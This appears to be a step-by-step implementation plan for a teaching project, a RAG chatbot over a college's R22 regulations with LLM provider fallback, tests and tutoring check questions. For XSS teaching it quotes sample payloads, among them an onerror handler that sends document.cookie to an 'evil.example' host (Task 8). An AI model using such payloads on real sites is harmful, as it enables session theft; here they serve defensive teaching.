# Stage 1: RAG Chatbot with Provider Fallback, Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:executing-plans to implement this plan task-by-task, inline, following `.kiro/steering/teaching.md`. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** A web chat page where anyone can ask questions about the VNR VJIET R22 regulations and get an answer with page/section citations, served by FastAPI, using Nebius → Gemini → Groq with hand-written fallback.

**Architecture:** One-time ingest (PDF → page text → chunks → local embeddings → index files on disk). At request time, FastAPI embeds the question, finds the top chunks with a hand-written cosine search, builds a numbered-source prompt, and calls the LLM client, which walks the provider list by the fallback rules. A plain HTML/JS page styled with Tailwind calls `/api/chat`.

**Tech Stack:** Python 3.12, FastAPI + Uvicorn, httpx (raw OpenAI-compatible calls, no SDK), pypdf, fastembed (`BAAI/bge-small-en-v1.5`, runs locally), numpy, python-dotenv, pytest + respx, Tailwind CSS v4 browser build.

**Spec:** `docs/superpowers/specs/2026-11-24-campus-rag-guard-design.md`

## Global Constraints

- No LangChain, LlamaIndex or LiteLLM. RAG steps and fallback are our own code.
- No API key in git, in logs, or in error messages. Keys only in `.env` (git-ignored).
- Provider order: Nebius, Gemini, Groq. Base URLs:
  - Nebius: `https://api.tokenfactory.nebius.com/v1/`
  - Gemini: `https://generativelanguage.googleapis.com/v1beta/openai/`
  - Groq: `https://api.groq.com/openai/v1`
- Fallback rules (from the spec): 200 answer → return; 200 refusal → return, no fallback; 429/5xx/timeout/connection error → next; 401/403 → next and log an error; 400 → stop, no fallback; all failed → "busy".
- Free tiers only. Model names come from `.env`, not code.
- Windows: run tools as `.venv\Scripts\python -m ...` so PowerShell execution policy never blocks us.
- The R22 PDF is not committed. Its SHA-256 is.
- Teaching rules in `.kiro/steering/teaching.md` apply to every task: explain before code, ask Karthik to explain each piece back, do not continue until he has.

## Review Focus

1. A provider returns HTTP 200 whose body is not JSON or has no `choices` → treat as that provider failing and fall back, never crash. (Task 3)
2. A provider returns 200 with empty content or `finish_reason == "content_filter"` → return the fixed refusal message, do not try the next provider. (Task 3)
3. The model's answer contains HTML such as `<img src=x onerror=alert(1)>` → the page shows it as text and runs nothing. (Task 8)
4. The model cites `[9]` when only 5 sources were sent → the invalid marker is removed from the answer. (Task 6)
5. A question that is only spaces, or longer than 1000 characters → HTTP 422 and the LLM is never called. (Task 7)

## File structure

```
campus-rag-guard/
  .env.example            provider keys and models (template, committed)
  .gitignore
  requirements.txt        pinned versions
  pytest.ini
  app/
    __init__.py
    config.py             reads .env → Settings with ordered Provider list
    llm.py                chat() with fallback rules
    rag/
      __init__.py
      ingest.py           PDF → pages → chunks; file hashing
      index.py            embedder, build/save/load index, cosine search
      answer.py           prompt building, citation clean-up, answer_question()
    main.py               FastAPI app: /api/chat, /api/health, static page
  static/
    index.html            chat page (Tailwind)
    app.js                send question, render answer and sources
  scripts/
    check_providers.py    live check of each key + list models
    build_index.py        verify PDF hash, build index into data/index/
  data/
    R22.sha256            committed hash of the official PDF
    (R22.pdf, index/)     git-ignored
  tests/
    test_config.py  test_llm.py  test_ingest.py  test_index.py
    test_answer.py  test_api.py  test_static.py
```

---

### Task 1: Python setup and project skeleton

**Teach first:** PATH (how Windows finds `python`), virtual environments (one project's libraries kept separate, like a separate `node_modules`), `requirements.txt`, `.gitignore`, why `.env` exists. Resource: https://docs.python.org/3/tutorial/venv.html

**Files:** Create `.gitignore`, `.env.example`, `requirements.txt`, `pytest.ini`, `app/__init__.py`, `tests/test_smoke.py`

- [ ] **Step 1: Add Python to the user PATH (only if not already there)**

```powershell
$py = "$env:LOCALAPPDATA\Programs\Python\Python312"
$user = [Environment]::GetEnvironmentVariable('Path','User')
if ($user -notlike "*$py*") { [Environment]::SetEnvironmentVariable('Path', "$py;$py\Scripts;$user", 'User') }
```
Then Karthik restarts Kiro. Check: `python --version` → `Python 3.12.10`.

- [ ] **Step 2: Create the virtual environment**

Run: `python -m venv .venv` then `.venv\Scripts\python -m pip install --upgrade pip`

- [ ] **Step 3: Write `.gitignore`**: `.venv/`, `.env`, `__pycache__/`, `.pytest_cache/`, `data/R22.pdf`, `data/index/`.

- [ ] **Step 4: Write `.env.example`** with empty values: `NEBIUS_API_KEY`, `NEBIUS_MODEL`, `GEMINI_API_KEY`, `GEMINI_MODEL`, `GROQ_API_KEY`, `GROQ_MODEL`, `LLM_TIMEOUT_SECONDS=20`. Karthik copies it to `.env` and fills in keys himself in the editor (never in chat).

- [ ] **Step 5: Install dependencies and pin them**

Run: `.venv\Scripts\python -m pip install fastapi "uvicorn[standard]" httpx python-dotenv pypdf fastembed numpy pytest respx`
Then write the installed versions of those packages (from `pip freeze`) into `requirements.txt` as `name==version`.

- [ ] **Step 6: Write `pytest.ini`** with `pythonpath = .` and `testpaths = tests`, and `tests/test_smoke.py` with `def test_smoke(): import app`.

- [ ] **Step 7: Verify**

Run: `.venv\Scripts\python -m pytest -q` → `1 passed`. Run: `git status` → `.env` and `.venv` not listed.

- [ ] **Step 8: Commit** `chore: python project skeleton`

- [ ] **Step 9: Check questions** (examples): Why does each project get its own `.venv`? What would happen if `.env` were not in `.gitignore` and you pushed to GitHub? Why pin exact versions?

---

### Task 2: Settings and provider list

**Teach first:** Python `dataclass` (like a C++ struct), environment variables, failing early with a clear message.

**Files:** Create `app/config.py`, `tests/test_config.py`

**Interfaces:**
- Produces:
  - `@dataclass(frozen=True) class Provider: name: str; base_url: str; api_key: str; model: str`
  - `@dataclass(frozen=True) class Settings: providers: list[Provider]; timeout_seconds: float; pdf_path: Path; index_dir: Path`
  - `def load_settings(env: Mapping[str, str] | None = None) -> Settings` (None → read `.env` + `os.environ`)
  - `class ConfigError(Exception)`
  - `def __repr__` on `Provider` hides the key: shows `api_key='***'`.

- [ ] **Step 1: Write failing tests** in `tests/test_config.py`:
  - `test_providers_in_fixed_order`: all three keys and models set → names `["nebius", "gemini", "groq"]`, base URLs as in Global Constraints.
  - `test_provider_without_key_is_skipped`: Gemini key empty → names `["nebius", "groq"]`, and a warning is logged naming `gemini`.
  - `test_provider_without_model_is_skipped`: same, for a missing model.
  - `test_no_providers_raises`: all keys empty → `ConfigError` whose message mentions `.env`.
  - `test_repr_hides_key`: `"secret-123" not in repr(provider)`.
  - `test_timeout_default`: unset → `20.0`.
  - Defaults: `pdf_path == Path("data/R22.pdf")`, `index_dir == Path("data/index")`.

- [ ] **Step 2: Run** `.venv\Scripts\python -m pytest tests/test_config.py -v` → FAIL (module not found).

- [ ] **Step 3: Implement `app/config.py`** with the interfaces above. Base URLs are constants in this file.

- [ ] **Step 4: Run tests** → PASS.

- [ ] **Step 5: Commit** `feat: settings and provider list`

- [ ] **Step 6: Karthik explains** `load_settings` line by line. Check questions: Why skip a provider without a key instead of crashing? Why hide the key in `repr`, and where could a `repr` end up being printed?

---

### Task 3: LLM client with fallback

**Teach first:** what an HTTP request looks like (method, URL, headers, JSON body), the chat-completions request/response shape, Python exceptions vs C++ exceptions, and **mocking**: why tests use respx instead of calling real APIs (free, fast, can simulate a 503 on demand). Resources: https://www.python-httpx.org/quickstart/ and https://lundberg.github.io/respx/guide/

**Files:** Create `app/llm.py`, `tests/test_llm.py`

**Interfaces:**
- Consumes: `Provider` from Task 2.
- Produces:
  - `REFUSAL_MESSAGE = "Sorry, I can't help with that request."`
  - `@dataclass(frozen=True) class LLMResult: text: str; provider: str; refused: bool`
  - `class AllProvidersBusy(Exception)` with `.failures: list[tuple[str, str]]` (provider name, short reason such as `"429"`, `"timeout"`, `"bad response"`)
  - `class ProviderRejectedRequest(Exception)` with `.provider: str`
  - `def chat(messages: list[dict], providers: list[Provider], client: httpx.Client, timeout: float) -> LLMResult`
- Request: `POST {base_url}chat/completions` (join so there is exactly one `/`), header `Authorization: Bearer <key>`, body `{"model", "messages", "temperature": 0.2}`.
- Logger name `campus.llm`. Log provider name and outcome per attempt. Never the key, never the headers.

- [ ] **Step 1: Write failing tests** in `tests/test_llm.py` with respx, three fake providers `p1, p2, p3`:
  - `test_returns_first_answer`: p1 200 `"hi"` → `LLMResult("hi", "p1", False)`; p2 not called.
  - `test_falls_back_on_429`, `test_falls_back_on_503`, `test_falls_back_on_timeout` (respx side effect `httpx.ReadTimeout`), `test_falls_back_on_connect_error` → answer from p2.
  - `test_falls_back_on_401_and_logs_error`: p1 401 → answer from p2, and a log record at ERROR level mentions `p1`.
  - `test_stops_on_400`: p1 400 → raises `ProviderRejectedRequest` with `.provider == "p1"`; p2 route `.called is False`.
  - `test_refusal_does_not_fall_back`: p1 200 with `finish_reason: "content_filter"` and empty content → `LLMResult(REFUSAL_MESSAGE, "p1", True)`; p2 not called.
  - `test_empty_content_is_refusal`: p1 200 with content `""` → same as above.
  - `test_non_json_200_falls_back`: p1 200 body `"<html>oops</html>"` → answer from p2.
  - `test_missing_choices_falls_back`: p1 200 `{}` → answer from p2.
  - `test_all_fail_raises_busy`: p1 429, p2 503, p3 timeout → `AllProvidersBusy` with failures `[("p1","429"),("p2","503"),("p3","timeout")]`.
  - `test_key_never_logged_or_raised`: keys `"sk-secret-1"` etc.; run the all-fail case with `caplog` at DEBUG; no key appears in any log message or in `str(exc)`.
  - `test_sends_bearer_key_and_model`: inspect the recorded request: header and `model` field correct.

- [ ] **Step 2: Run** → FAIL.

- [ ] **Step 3: Implement `chat()`**. Loop over providers in order; classify each outcome with the Global Constraints rules; collect failures; raise `AllProvidersBusy` at the end.

- [ ] **Step 4: Run tests** → PASS.

- [ ] **Step 5: Commit** `feat: LLM client with provider fallback`

- [ ] **Step 6: Karthik explains** the loop and each branch. Check questions: Which branch stops attackers shopping for the weakest provider? Why is a 200 with an HTML body treated as a failure? Why does the test use `sk-secret-1` instead of a real key?

---

### Task 4: Real provider check (with Karthik's keys)

**Teach first:** the `/models` endpoint, rate limits on free tiers.

**Files:** Create `scripts/check_providers.py`

- [ ] **Step 1: Write `scripts/check_providers.py`**: for each configured provider, `GET {base_url}models` and print up to 15 model IDs, then call `chat()` with only that provider and `"Reply with the single word OK."`, printing provider name, status (`ok`, or the exception class and failure reason) and elapsed seconds. Prints never include keys.

- [ ] **Step 2: Karthik fills `.env`** in the editor (keys from each console; models chosen from the printed lists, preferring a fast instruct model on each). Run: `.venv\Scripts\python scripts/check_providers.py` → each provider prints `ok`.

- [ ] **Step 3: Commit** `chore: provider check script`

- [ ] **Step 4: Check question:** Stop Nebius by putting a wrong key in `.env` temporarily. Before running, predict what the script prints for Nebius and why; then run it and compare.

---

### Task 5: PDF ingest, chunking and file hash

**Teach first:** why RAG splits documents (models have limited input; small pieces make search precise), chunk size and overlap with a drawing, and SHA-256 as a fingerprint (any change to the file changes the hash, which is the **integrity** from the CIA triad).

**Files:** Create `app/rag/__init__.py`, `app/rag/ingest.py`, `tests/test_ingest.py`, `data/R22.sha256`

**Interfaces:**
- Produces:
  - `@dataclass(frozen=True) class Chunk: id: int; page: int; section: str; text: str`
  - `def extract_pages(pdf_path: Path) -> list[tuple[int, str]]` (page numbers start at 1)
  - `def chunk_pages(pages: list[tuple[int, str]], size_words: int = 200, overlap_words: int = 40) -> list[Chunk]`
  - `def sha256_file(path: Path) -> str` (lowercase hex)
- Chunks never cross a page boundary. `section` is the most recent heading seen so far (carried across pages), matched by `^\s*(\d+(?:\.\d+)*)\.?\s+([A-Z][A-Za-z0-9 ,&/()\-]{2,80})\s*$` per line, stored as `"<number> <title>"`; `""` before the first heading. Ids are 0..n-1 in order.

- [ ] **Step 1: Write failing tests** using synthetic pages (no real PDF):
  - `test_short_page_is_one_chunk`; `test_overlap_repeats_last_words` (250 words, size 200, overlap 40 → 2 chunks; chunk 2 starts with words 160..); `test_chunks_keep_page_number`; `test_section_carries_across_pages` (heading `"8.2 Attendance Requirements"` on page 3 → chunk on page 4 has that section); `test_empty_page_gives_no_chunk`; `test_overlap_not_smaller_than_size_raises` (`ValueError`); `test_ids_are_sequential`.
  - `test_sha256_file`: hash of a temp file with `b"abc"` == `"ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"`.

- [ ] **Step 2: Run** → FAIL. **Step 3: Implement.** **Step 4: Run** → PASS.

- [ ] **Step 5: Get the PDF.** Karthik downloads the official R22 B.Tech regulations from the college website or academic section (not a Scribd copy) to `data/R22.pdf`. Run `.venv\Scripts\python -c "from app.rag.ingest import sha256_file; from pathlib import Path; Path('data/R22.sha256').write_text(sha256_file(Path('data/R22.pdf')) + '\n')"` (written from Python, because PowerShell's `>` saves UTF-16 and would break reading it back). Readers of this file use `.strip()`. Also print the first 2 chunks of the real PDF to check the text extracted cleanly and headings were found.

- [ ] **Step 6: Commit** `feat: PDF ingest, chunking, hash` (includes `data/R22.sha256`, not the PDF)

- [ ] **Step 7: Karthik explains** `chunk_pages`. Check questions: What breaks if overlap is 0 and an answer sits across two chunks? Why keep the hash in git but not the PDF?

---

### Task 6: Embeddings, search, and answers with citations

**Teach first:** embeddings (text → list of numbers, similar meaning → nearby numbers), cosine similarity with a 2-D drawing, why normalised vectors make cosine a dot product, and how the prompt carries numbered sources. Resources: https://www.sbert.net/docs/sentence_transformer/usage/semantic_textual_similarity.html and https://qdrant.github.io/fastembed/

**Files:** Create `app/rag/index.py`, `app/rag/answer.py`, `scripts/build_index.py`, `tests/test_index.py`, `tests/test_answer.py`

**Interfaces:**
- Consumes: `Chunk`, `extract_pages`, `chunk_pages`, `sha256_file` (Task 5); `chat`, `LLMResult` (Task 3).
- Produces (`index.py`):
  - `class Embedder(Protocol): name: str; def embed_documents(self, texts: list[str]) -> np.ndarray; def embed_query(self, text: str) -> np.ndarray` (rows L2-normalised, float32)
  - `class FastEmbedder` implementing it with `BAAI/bge-small-en-v1.5` (`query_embed` for queries)
  - `@dataclass class Index: chunks: list[Chunk]; vectors: np.ndarray; pdf_sha256: str; embedder_name: str`
  - `def build_index(chunks, embedder, pdf_sha256) -> Index`; `def save_index(index, dir: Path) -> None`; `def load_index(dir: Path, expected_sha256: str) -> Index`
  - `class StaleIndex(Exception)` raised by `load_index` when the stored hash differs from `expected_sha256`
  - `def search(index: Index, query: str, embedder: Embedder, k: int = 5) -> list[tuple[Chunk, float]]` (scores descending; `vectors @ q`, then `np.argsort`, written by hand)
  - Files in `dir`: `vectors.npy`, `chunks.json`, `meta.json`.
- Produces (`answer.py`):
  - `NOT_FOUND = "I couldn't find this in the R22 regulations."`
  - `@dataclass(frozen=True) class Source: n: int; page: int; section: str; excerpt: str` (excerpt = first 300 chars)
  - `@dataclass(frozen=True) class Answer: text: str; sources: list[Source]; provider: str; refused: bool`
  - `def build_messages(question: str, hits: list[tuple[Chunk, float]]) -> list[dict]`: a system message telling the model to answer only from the numbered sources, cite as `[n]`, and reply exactly `NOT_FOUND` otherwise; a user message with sources as `[n] (page p, section s)\n<text>` followed by the question.
  - `def clean_citations(text: str, n_sources: int) -> str` removes `[k]` markers with `k < 1` or `k > n_sources`.
  - `def answer_question(question: str, index: Index, embedder: Embedder, llm: Callable[[list[dict]], LLMResult], k: int = 5) -> Answer`

- [ ] **Step 1: Write failing tests.** Tests use a `FakeEmbedder` (hashes words into a 64-dim vector, normalised) so they never download a model.
  - `test_index.py`: `test_search_ranks_matching_chunk_first`; `test_search_k_larger_than_index`; `test_scores_descending`; `test_save_then_load_roundtrip` (same chunks, `np.allclose` vectors); `test_load_with_wrong_hash_raises_stale`.
  - `test_answer.py`: `test_messages_number_sources_with_page_and_section`; `test_question_is_in_user_message_after_sources`; `test_clean_citations_removes_out_of_range` (`"See [2] and [9]."`, 5 sources → `"See [2] and ."` with the double space collapsed); `test_answer_returns_sources_and_provider` (fake llm returns `LLMResult("Rule [1].", "p1", False)`); `test_refusal_passes_through` (`refused=True` kept).

- [ ] **Step 2: Run** → FAIL. **Step 3: Implement** `index.py` then `answer.py`. **Step 4: Run** → PASS.

- [ ] **Step 5: Write `scripts/build_index.py`**: load settings, check `data/R22.pdf` exists (else print how to get it and exit 1), compare `sha256_file` with `data/R22.sha256` (mismatch → print both hashes and exit 1), then extract, chunk, embed and save to `data/index/`. Print chunk count and seconds taken. Run it → succeeds; second run with a 1-byte-changed copy of the PDF → exits 1.

- [ ] **Step 6: Commit** `feat: embeddings, search and cited answers`

- [ ] **Step 7: Karthik explains** `search` and `build_messages`. Check questions: Why do tests use `FakeEmbedder`? What does `StaleIndex` protect against? The system prompt says "only use sources". Is that a security control? (Expected: no, it guides behaviour; it is not enforcement.)

---

### Task 7: FastAPI server

**Teach first:** routes, request/response models with Pydantic (validation at the trust boundary), status codes we choose (422/503/400), dependency injection so tests can swap in fakes. Resource: https://fastapi.tiangolo.com/tutorial/body/

**Files:** Create `app/main.py`, `tests/test_api.py`

**Interfaces:**
- Consumes: `load_settings` (Task 2), `chat`, `AllProvidersBusy`, `ProviderRejectedRequest` (Task 3), `load_index`, `FastEmbedder`, `answer_question` (Task 6).
- Produces:
  - `def create_app(index: Index, embedder: Embedder, llm: Callable[[list[dict]], LLMResult]) -> FastAPI`
  - Module-level `app` built from real settings at startup (`load_index(settings.index_dir, <hash from data/R22.sha256>)`); if the index is missing or stale, startup fails with a message saying to run `scripts/build_index.py`.
  - `POST /api/chat` body `{"question": str}`: stripped, 1 to 1000 chars → `{"answer", "sources": [{"n","page","section","excerpt"}], "provider", "refused"}`
  - `AllProvidersBusy` → 503 `{"detail": "All AI providers are busy right now. Please try again in a minute."}`
  - `ProviderRejectedRequest` → 400 `{"detail": "The AI provider rejected this request."}`
  - `GET /api/health` → `{"status": "ok", "chunks": <int>}`
  - `GET /` → `static/index.html`; `/static` serves the folder.

- [ ] **Step 1: Write failing tests** with `TestClient(create_app(fake_index, FakeEmbedder(), fake_llm))`:
  - `test_chat_returns_answer_and_sources`; `test_blank_question_is_422_and_llm_not_called` (`"   "`); `test_too_long_question_is_422_and_llm_not_called` (1001 chars); `test_missing_field_is_422`; `test_busy_maps_to_503_with_message`; `test_rejected_maps_to_400`; `test_health_reports_chunk_count`; `test_root_serves_html` (status 200, `text/html`); `test_error_body_has_no_internal_details` (busy case: response text does not contain provider names or `Traceback`).

- [ ] **Step 2: Run** → FAIL. **Step 3: Implement.** **Step 4: Run** → PASS.

- [ ] **Step 5: Try it live:** `.venv\Scripts\python -m uvicorn app.main:app --reload`, open `http://localhost:8000/docs`, ask one question through the docs page.

- [ ] **Step 6: Commit** `feat: FastAPI chat API`

- [ ] **Step 7: Karthik explains** the `/api/chat` route. Check questions: Why reject a 5000-character question before calling the model (two reasons: cost and attack surface)? Why does the 503 message not say which providers failed?

---

### Task 8: Chat page

**Teach first:** HTML/CSS/JS roles in practice, `fetch()`, the DOM, and **XSS**: why `innerHTML` with model output is dangerous and `textContent` is safe (demonstrate with `<img src=x onerror=alert(1)>`). Resource: https://portswigger.net/web-security/cross-site-scripting

**Files:** Create `static/index.html`, `static/app.js`, `tests/test_static.py`

**Interfaces:**
- Consumes: `POST /api/chat`, `GET /api/health` (Task 7).

- [ ] **Step 1: Write failing tests** in `tests/test_static.py`: `test_app_js_never_uses_innerhtml` (`"innerHTML" not in` the file text, also `outerHTML`, `insertAdjacentHTML`, `document.write`); `test_index_loads_app_js`.

- [ ] **Step 2: Run** → FAIL.

- [ ] **Step 3: Build the page**: Tailwind v4 browser build (`https://cdn.jsdelivr.net/npm/@tailwindcss/browser@4`); header "Campus RAG Guard · R22 Regulations"; message list (user right, bot left); under each bot answer a collapsible "Sources" list showing `[n] page p · section s` with the excerpt; a small badge with the provider name; a "thinking…" state that disables the send button; Enter sends, Shift+Enter adds a new line; clear messages for 422 ("Please type a question (max 1000 characters)."), 503 (server's detail), 400, and network failure. All model text is inserted with `textContent` / `createElement`.

- [ ] **Step 4: Run tests** → PASS.

- [ ] **Step 5: Manual check** (server running): ask 3 real questions (e.g. minimum attendance, how SGPA is calculated, condonation rules); check the sources open and point to the right pages in the PDF. Then stop the server's internet (or put wrong keys in `.env`) and check the busy message appears. Screenshot the working page for the README.

- [ ] **Step 6: Commit** `feat: chat page`

- [ ] **Step 7: Karthik explains** how `app.js` sends and renders a message. Check question: An attacker gets the model to output `<img src=x onerror=fetch('https://evil.example/?c='+document.cookie)>`. What happens on our page, and what would happen if we used `innerHTML`?

---

### Task 9: Stage 1 wrap-up

**Files:** Create `README.md`; modify `docs/PROGRESS.md`

- [ ] **Step 1: Full test run** `.venv\Scripts\python -m pytest -q` → all pass, no network used (respx blocks unmocked calls).

- [ ] **Step 2: Write `README.md`**: one-paragraph description, screenshot, setup steps (venv, `.env` from `.env.example`, get the PDF, `build_index.py`, `uvicorn`), how fallback works (the rules table), and a "Roadmap" listing stages 2 to 7.

- [ ] **Step 3: Update `docs/PROGRESS.md`**: concepts checked this stage, anything Karthik still found shaky, next stage = evaluation set.

- [ ] **Step 4: Commit** `docs: stage 1 README and progress`

- [ ] **Step 5: Ask Karthik** whether to create the public GitHub repo now and push (public action, his call).

- [ ] **Step 6: Final check question** (interview-style, no notes): "Walk me through what happens, from the moment I press Enter to the moment I see the answer, including what happens if Nebius is down."
